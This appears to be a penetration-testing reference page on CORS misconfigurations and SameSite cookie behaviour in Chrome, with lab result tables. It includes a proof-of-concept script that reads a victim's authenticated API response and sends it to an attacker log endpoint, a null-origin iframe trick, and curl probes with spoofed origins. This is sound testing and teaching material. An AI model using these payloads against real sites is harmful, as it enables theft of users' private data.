# CORS and SameSite

{% hint style="info" %}
Reproduced in a real browser: headless Google Chrome 158 loading an attacker page on `http://evil.localhost:9002` against an API on `http://api.localhost:9001` (different sites). The victim had four session cookies set seconds before, one per `SameSite` mode, and the API reported which ones it received. Other browsers were not tested.
{% endhint %}

## Which cookies reach the target

Whether a CORS misconfiguration or a CSRF is exploitable depends first on the cookie, not on the headers.

| Request from the attacker page | `SameSite=None; Secure` | `SameSite=Lax` | `SameSite=Strict` | No SameSite attribute |
| --- | --- | --- | --- | --- |
| `fetch(url, {credentials: 'include'})` | Sent | Not sent | Not sent | Not sent |
| Top-level navigation, GET (`location = url`) | Sent | Sent | Not sent | Sent |
| Top-level form, POST | Sent | Not sent | Not sent | **Sent** |

* A cookie with **no SameSite attribute** was sent on a cross-site form POST. Chrome treats it as `Lax`, but allows it on top-level POST requests while the cookie is recent (it was set a few seconds earlier in the lab). CSRF by form POST works against a user who has just logged in.
* For `fetch` or `XMLHttpRequest` with credentials, only `SameSite=None` cookies are sent. A CORS misconfiguration on an application whose session cookie is `Lax` or has no attribute returned the response of an anonymous user.
* Session cookies without `Max-Age` or `Expires` are lost when the browser closes.

## CORS misconfigurations

Result of `fetch('http://api.localhost:9001/me', {credentials: 'include'})` from the attacker page:

| Server response headers | Result |
| --- | --- |
| `Access-Control-Allow-Origin: <reflected Origin>` + `Access-Control-Allow-Credentials: true` | Response read, with the `SameSite=None` cookie |
| Origin checked with a suffix match (`/localhost:9002$/`, any host ending like the trusted one) + credentials | Response read, with the `SameSite=None` cookie |
| `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true` | Blocked by the browser |
| `Access-Control-Allow-Origin: *` (request sent without credentials) | Response read, no cookies |
| No CORS headers | Blocked |

```html
<!-- Proof of concept for the reflected Origin case -->
<script>
fetch('https://target/api/me', {credentials: 'include'})
  .then(r => r.text())
  .then(t => fetch('https://attacker/log?d=' + encodeURIComponent(t), {mode: 'no-cors'}));
</script>
```

### Origin: null

A sandboxed iframe sends `Origin: null`. In the lab the request from `<iframe sandbox="allow-scripts">` arrived with `"origin":"null"` and the `SameSite=None` cookie, and was readable with the reflecting configuration.

```html
<iframe sandbox="allow-scripts" src="https://attacker/frame.html"></iframe>
```

The configuration that allows only the literal `null` origin could not be completed in the lab (the test page stopped before reaching it), so it is not confirmed here.

## Checking from the command line

```bash
#Does the server reflect an arbitrary origin and allow credentials
curl -s -D- -o /dev/null -H 'Origin: https://evil.example' https://target/api/me | grep -i 'access-control'

#Suffix and prefix mistakes
curl -s -D- -o /dev/null -H 'Origin: https://eviltarget.com' https://target/api/me | grep -i 'access-control'
curl -s -D- -o /dev/null -H 'Origin: https://target.com.evil.example' https://target/api/me | grep -i 'access-control'
curl -s -D- -o /dev/null -H 'Origin: null' https://target/api/me | grep -i 'access-control'

#Then check the session cookie: without SameSite=None the finding has no impact through fetch
curl -s -D- -o /dev/null https://target/login | grep -i 'set-cookie'
```

The curl commands only show the headers. They were not part of the browser test.
